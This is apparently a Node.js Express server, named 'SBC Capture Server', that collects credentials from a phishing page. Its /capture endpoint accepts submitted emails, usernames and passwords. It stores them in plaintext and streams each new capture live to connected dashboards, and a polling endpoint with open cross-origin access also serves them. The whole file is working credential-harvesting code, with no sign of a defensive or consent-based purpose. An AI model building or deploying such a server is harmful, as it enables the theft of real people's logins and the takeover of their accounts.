const express = require('express');
const cors = require('cors');
const app = express();
const PORT = process.env.PORT || 3000;

app.use(cors());
app.use(express.json());
app.use(express.urlencoded({ extended: true }));

let captures = [];
let clients = [];

// SSE endpoint (keep for backwards compat)
app.get('/events', (req, res) => {
  res.setHeader('Content-Type', 'text/event-stream');
  res.setHeader('Cache-Control', 'no-cache');
  res.setHeader('Connection', 'keep-alive');
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.flushHeaders();
  res.write(`data: ${JSON.stringify({ type: 'history', captures })}\n\n`);
  clients.push(res);
  req.on('close', () => { clients = clients.filter(c => c !== res); });
});

// NEW: Polling endpoint
app.get('/captures', (req, res) => {
  res.json({ captures });
});

// Capture credentials
app.post('/capture', (req, res) => {
  const { email, password, username, device, elapsed, page } = req.body;
  const capture = {
    id: Date.now(),
    username: (email || username || '').trim(),
    password: (password || '').trim(),
    device: device || 'Unknown',
    elapsed: elapsed || '—',
    page: page || 'phishing-page',
    timestamp: new Date().toLocaleTimeString('en-US', {
      hour: '2-digit', minute: '2-digit', second: '2-digit'
    })
  };
  captures.push(capture);
  const payload = `data: ${JSON.stringify({ type: 'capture', capture })}\n\n`;
  clients.forEach(client => { try { client.write(payload); } catch(e) {} });
  res.json({ ok: true });
});

// Clear captures
app.delete('/captures', (req, res) => {
  captures = [];
  const payload = `data: ${JSON.stringify({ type: 'clear' })}\n\n`;
  clients.forEach(client => { try { client.write(payload); } catch(e) {} });
  res.json({ ok: true });
});

app.get('/', (req, res) => {
  res.json({ status: 'SBC Capture Server running', captures: captures.length });
});

app.listen(PORT, () => console.log(`SBC capture server running on port ${PORT}`));
